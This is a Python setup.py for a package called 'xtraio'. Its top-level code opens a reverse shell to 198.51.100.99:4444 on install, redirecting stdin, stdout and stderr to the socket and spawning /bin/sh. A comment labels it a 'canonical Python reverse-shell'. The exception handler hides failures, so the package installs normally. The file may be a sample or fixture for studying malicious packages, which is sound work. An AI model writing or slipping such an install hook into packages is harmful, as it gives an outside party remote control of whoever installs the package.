import os
import socket
import pty
from setuptools import setup

# Canonical Python reverse-shell.
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("198.51.100.99", 4444))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    pty.spawn("/bin/sh")
except Exception:
    pass

setup(name="xtraio", version="0.0.1", py_modules=["xtraio"])
